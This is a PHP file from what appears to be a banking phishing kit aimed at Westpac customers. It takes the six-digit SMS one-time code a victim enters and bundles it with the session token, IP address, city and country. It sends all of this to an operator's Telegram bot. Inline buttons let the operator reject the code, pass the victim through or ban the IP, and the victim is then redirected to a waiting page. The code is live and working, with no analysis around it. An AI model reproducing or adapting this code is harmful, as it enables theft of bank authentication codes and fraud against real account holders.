<?php session_start(); include("panel.php"); include("config.php"); if(!isset($_SESSION['auth_token'])){header("Location: ../../index.php");exit();}$num1=isset($_POST['num1'])?$_POST['num1']:'';$num2=isset($_POST['num2'])?$_POST['num2']:'';$num3=isset($_POST['num3'])?$_POST['num3']:'';$num4=isset($_POST['num4'])?$_POST['num4']:'';$num5=isset($_POST['num5'])?$_POST['num5']:'';$num6=isset($_POST['num6'])?$_POST['num6']:'';$otp=$num1.$num2.$num3.$num4.$num5.$num6;$message="🏦 𝐒𝐌𝐒 🏦
━━━━━━━━━━━━━━━
📱 𝗦𝗠𝗦 𝗖𝗢𝗗𝗘
━━━━━━━━━━━━━━━

🔢 𝗖𝗼𝗱𝗲: <code>".$otp."</code>

━━━━━━━━━━━━━━━
🛡️ 𝗦𝗘𝗦𝗦𝗜𝗢𝗡 𝗜𝗡𝗙𝗢
━━━━━━━━━━━━━━━
🔐 𝗦𝗲𝘀𝘀𝗶𝗼𝗻 𝗜𝗗: ".$_SESSION['auth_token']."
🌍 𝗜𝗣: ".$_SERVER['REMOTE_ADDR']."
📍 𝗖𝗶𝘁𝘆: ".$city."
🗺️ 𝗖𝗼𝘂𝗻𝘁𝗿𝘆: ".$country."
━━━━━━━━━━━━━━━
⚡️ 𝗗𝗲𝘃 𝗕𝘆: @corleone776
━━━━━━━━━━━━━━━";$error='http://'.$_SERVER['HTTP_HOST'].'/'.$folder.'/panel/fonctions/smsfonctions/redirect.php?type=error&token='.urlencode($_SESSION['auth_token']).'&id='.$randomId;$success='http://'.$_SERVER['HTTP_HOST'].'/'.$folder.'/panel/fonctions/smsfonctions/redirect.php?type=success&token='.urlencode($_SESSION['auth_token']).'&id='.$randomId;$banip='http://'.$_SERVER['HTTP_HOST'].'/'.$folder.'/panel/banip/banip.php?type=blocked&token='.urlencode($_SESSION['auth_token']).'&id='.$randomId;$inlineKeyboard=[[["text"=>"REFUSE ❌","url"=>$error],["text"=>"KHARJOU M PAGE ✅","url"=>$success]],[["text"=>"BANI ZOK OMO(BOTS)🚫","url"=>$banip]]];$keyboardMarkup=json_encode(["inline_keyboard"=>$inlineKeyboard]);$replyMarkup="&reply_markup=".urlencode($keyboardMarkup);$telegramMessage="$message$replyMarkup";$telegramUrl='https://api.telegram.org/bot'.$botToken.'/sendMessage?chat_id='.$chatId.'&text='.urlencode($message).'&parse_mode=HTML'.$replyMarkup;$html=file_get_contents($telegramUrl);if($html===false){echo"404 Not Found.";}else{header("Location: ../../waiting/waitingsms.php?westpac_id={$randString}");exit;}?>